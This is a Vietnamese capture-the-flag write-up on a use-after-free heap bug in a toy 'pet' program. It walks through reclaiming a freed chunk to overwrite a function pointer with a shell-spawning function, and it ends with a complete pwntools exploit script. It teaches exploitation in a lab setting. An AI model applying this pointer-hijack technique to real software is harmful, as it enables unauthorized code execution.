# Source

*Video anh Trí*: [[Heap] Bài 4: Use-After-Free](https://youtu.be/aU1_PXlMBhg)

# Use-After-Free
*User-After-Free* là một lỗ hổng khi mà chương trình cho phép truy cập vùng nhớ kể cả sau khi đã free.

Ví dụ: 

- Ban đầu khởi tạo `*ptr = malloc()`
- sau đó `free(ptr)`
- Chương trình không xóa ptr mà dùng tiếp

Nếu con trỏ đó vẫn được dùng cho các thao tác gọi hàm mà không được dọn dẹp thì người khai thác có thể cài các lệnh chuyển hướng để tạo shell, lấy flag.

# Phân tích challenge

<img width="877" height="572" alt="image" src="https://github.com/user-attachments/assets/dc0a9dd8-2b94-40f4-990f-08ae03047538" />

Chương trình lấy đầu vào người dùng nhập để thực thi 1 trong 4 hàm: `add_pet(v5)`, `edit_pet(v5)`, `remove_pet(v5)`, `play_sound(v5)`

### 1. `add_pet(v5)`

<img width="932" height="666" alt="image" src="https://github.com/user-attachments/assets/898382a7-1554-440f-b6dd-3100f3f4a425" />

Trong hàm này sử dụng pet_list là mảng các struct có cấu trúc:

    struct pet{
        char* name;
        char* sound;
    };

`pet_list[a1]->sound` sẽ được gán 1 địa chỉ tới một trong các hàm cat_sound(), dog_sound(), duck_sound().

`pet_list[a1]->name` được gán một địa chỉ chunk Heap. Kích thước và nội dung vùng nhớ do người dùng nhập.

### 2. `edit_pet(v5)`

<img width="707" height="302" alt="image" src="https://github.com/user-attachments/assets/b439f254-b948-41a2-b1ae-b801c4fe3976" />

Hàm cho phép gán lại địa chỉ vùng nhớ Heap mới vào name. Kích thước và nội dung vùng nhớ do người dùng nhập.

### 3. `remove_pet(v5)`

<img width="656" height="137" alt="image" src="https://github.com/user-attachments/assets/fefa3cf8-e60c-4def-8ef7-89004742e9f0" />

Free chunk trong phần tử `pet_list[a1]` và `pet_list[a1]->name`. Tuy nhiên, con trỏ `pet_list[a1]` không bị xóa tạo ra lỗ hổng *Use-After-Free*.

### 4. `play_sound(v5)`

<img width="515" height="127" alt="image" src="https://github.com/user-attachments/assets/c0be75e9-7ac2-43c4-8510-3ee1b641314b" />

Thực thi hàm được lưu trong `pet_list[a1]->sound`.

### Mục tiêu khai thác

<img width="418" height="165" alt="image" src="https://github.com/user-attachments/assets/31a77e4d-4eba-44b1-9811-c77c7c333ea5" />

Trong chương trình có hàm `human_sound()` gọi system('/bin/sh').

Để tạo shell thì cần đưa `human_sound()` vào `pet_list[a1]->sound`. Sau đó gọi `play_sound(v5)` để thực thi.

## Mitigation

<img width="1003" height="298" alt="image" src="https://github.com/user-attachments/assets/79309bcc-d258-4300-8c2a-2038d0e69977" />

Vì No PIE nên các địa chỉ binary tĩnh.

## Khai thác

<img width="753" height="230" alt="image" src="https://github.com/user-attachments/assets/2315e147-9945-4fce-85e5-0d067116f1ec" />

Khi gọi `add_pet(v5)` thì sẽ tạo được 1 chunk kích thước 0x20. Khi free chunk này thì nó sẽ được đưa vào bins để tái sử dụng.

Nếu ta dùng `edit_pet(v5)` và yêu cầu kích thước 0x10 thì sẽ lấy được đúng chunk 0x20 trong bins đưa vào `pet_list[a1]->name` làm buffer.

Lúc này ta có thể ghi đè lên `pet_list[a1]->sound`.

Luồng thực thi:

    p.sendlineafter(b'>',b'1')
    p.sendlineafter(b'Index:',b'0')
    p.sendlineafter(b'>',b'2')
    p.sendlineafter(b'Name size:',b'32')
    p.sendlineafter(b'Name:',b'first')

- Đầu tiên gọi `add_pet(0)`, name size phải nhập kích thước sao cho không vào bin 0x20 khi free.

<br>

    p.sendlineafter(b'>',b'3')
    p.sendlineafter(b'Index:',b'0')
    
- free chunk pet_list[0] để đưa vào bins
  
<br>

    p.sendlineafter(b'>',b'2')
    p.sendlineafter(b'Index:',b'0')
    p.sendlineafter(b'Name size:',b'16')
    
    payload=b'A'*8
    payload+=p64(exe.sym['human_sound'])[:7]    //nhập 15 BYTES do fgets chèn NULL BYTE ở cuối
    p.sendlineafter(b'Name:',payload)

- Gọi `edit_pet(0)` để ghi đè `human_sound()` lên chunk vừa free
  
<br>

    p.sendlineafter(b'>',b'4')
    p.sendlineafter(b'Index:',b'0')

- Gọi `play_sound(0)` gọi hàm `human_sound()`
  
<br>

## Sript python

    #!/usr/bin/env python3
    from pwn import *
    context.binary=exe=ELF('./uaf',checksec=False)
    p=process(exe.path)
    
    p.sendlineafter(b'>',b'1')
    p.sendlineafter(b'Index:',b'0')
    p.sendlineafter(b'>',b'2')
    p.sendlineafter(b'Name size:',b'32')
    p.sendlineafter(b'Name:',b'first')
    
    p.sendlineafter(b'>',b'3')
    p.sendlineafter(b'Index:',b'0')
    
    p.sendlineafter(b'>',b'2')
    p.sendlineafter(b'Index:',b'0')
    p.sendlineafter(b'Name size:',b'16')
    
    payload=b'A'*8
    payload+=p64(exe.sym['human_sound'])[:7]
    p.sendlineafter(b'Name:',payload)
    
    p.sendlineafter(b'>',b'4')
    p.sendlineafter(b'Index:',b'0')
    
    p.interactive()
